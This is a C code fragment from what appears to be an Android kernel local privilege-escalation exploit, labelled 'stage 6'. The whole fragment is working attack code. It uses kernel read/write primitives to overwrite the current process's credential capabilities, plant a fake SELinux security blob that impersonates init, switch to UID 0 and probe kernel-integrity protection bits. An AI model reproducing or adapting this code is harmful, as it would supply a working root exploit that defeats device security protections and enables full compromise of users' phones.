        /* ---------- 阶段 6 v7：SID=init(1570) 假 tsec；若 ctx 不符则把字符编码进退出码 ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0, taskp2 = 0;
          ssize_t o2 = noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          ssize_t o3 = noh_kread(hfd, (uintptr_t)eta, &taskp2, 8);
          int mypid = (int)getpid();
          if (!(o2 == 8 && taskp == taskp2 && taskp >= 0xffffffc000000000ULL && mypid > 0 && mypid < 0x8000)) return 27;
          uint64_t credp = 0, secp = 0;
          if (noh_kread(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &credp, 8) != 8 || credp < 0xffffffc000000000ULL) return 28;
          noh_kread(hfd, (uintptr_t)(credp + 0x78), &secp, 8);
          uint64_t full_caps = 0x7fffffffffULL;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x38), &full_caps, 8) != 8) return 29;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x40), &full_caps, 8) != 8) return 30;
          uintptr_t fake_tsec = payload_base + 0x5000;
          uint32_t tsec[6];
          memset(tsec, 0, sizeof(tsec));
          tsec[0] = 1570; tsec[1] = 1570;
          if (noh_kwrite(hfd, fake_tsec, tsec, sizeof(tsec)) != (ssize_t)sizeof(tsec)) return 31;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x78), &fake_tsec, 8) != 8) return 32;
          uint64_t backsec = 0;
          errno = 0;
          ssize_t rs = noh_kread(hfd, (uintptr_t)(credp + 0x78), &backsec, 8);
          int rse = errno;
          if (rs != 8 || backsec != (uint64_t)fake_tsec) return 40 + (rse > 20 ? 20 : rse);
          int cf = open("/proc/self/attr/current", O_RDONLY|O_CLOEXEC);
          if (cf < 0) { int ce = errno; return 60 + (ce > 30 ? 30 : ce); }
          char ctx[64]; memset(ctx, 0, sizeof(ctx));
          ssize_t cn = read(cf, ctx, 63);
          close(cf);
          if (cn <= 0) return 95;
          if (strncmp(ctx, "u:r:init", 8) != 0) {
            unsigned char c0 = (unsigned char)ctx[0], c1 = (unsigned char)ctx[1], c2 = (unsigned char)ctx[2];
            unsigned char c3 = (unsigned char)ctx[3], c4 = (unsigned char)ctx[4];
            if (c0 == 'u' && c1 == ':' && c2 == 'r' && c3 == ':') {
              if (c4 >= 'a' && c4 <= 'z') return 210 + (int)(c4 - 'a');   /* 210..235: u:r:<c4> */
              return 236 + (int)(c4 & 0x0f);
            }
            return 245 + (int)(c0 & 0x07);
          }
          errno = 0;
          long rg = syscall(SYS_setresgid, 0, 0, 0);
          int eg = errno;
          if (rg != 0) return 100 + (eg > 30 ? 30 : eg);
          errno = 0;
          long ru = syscall(SYS_setresuid, 0, 0, 0);
          int eu = errno;
          if (ru != 0) return 140 + (eu > 30 ? 30 : eu);
          {
            uint8_t ub = 0, gb = 0;
            noh_kread(hfd, (uintptr_t)(g_text + OFF_HKIP_UID_BITS + (unsigned)(mypid >> 3)), &ub, 1);
            noh_kread(hfd, (uintptr_t)(g_text + OFF_HKIP_GID_BITS + (unsigned)(mypid >> 3)), &gb, 1);
            LOG("[*] stage6: hkip bits uid=%02x gid=%02x (mask=%02x)",
                (unsigned)ub, (unsigned)gb, (unsigned)(1u << (mypid & 7)));
          }
          if (getuid() == 0 && geteuid() == 0) {
            uid0 = 1;
            LOG("[+] stage6: UID=0 OK");
            return 0;
          }
          return 175;
        }
